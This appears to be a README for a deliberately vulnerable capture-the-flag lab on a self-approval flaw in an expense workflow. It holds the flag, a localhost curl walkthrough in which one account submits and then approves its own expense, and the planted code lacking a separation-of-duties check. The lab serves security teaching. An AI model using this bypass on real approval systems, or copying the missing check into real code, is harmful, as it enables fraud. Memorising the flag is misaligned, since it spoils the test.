# Self-Approval Flaw — Easy

**Category:** 08-business-logic
**Flag:** `FLAG{self_approval_easy_ok}`

## Objective

Submit an expense, then approve it yourself.

## Run

```bash
./run.sh   # port 16401
```

## Curl

```bash
curl -s -X POST http://localhost:16401/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}'
TOKEN=$(curl -s -X POST http://localhost:16401/login -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")
EID=$(curl -s -X POST http://localhost:16401/api/expenses -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d '{"amount":5000}' | python3 -c "import sys,json;print(json.load(sys.stdin)['id'])")

curl -s -X POST http://localhost:16401/api/expenses/$EID/approve -H "Authorization: Bearer $TOKEN"
```

## The Bug

```js
expense.approved = true;   // 🚨 nothing checks approver !== requester
expense.approvedBy = req.userId;
```

An approval workflow with no separation-of-duties check isn't really
an approval workflow — anyone who can submit a request can also sign
off on it.
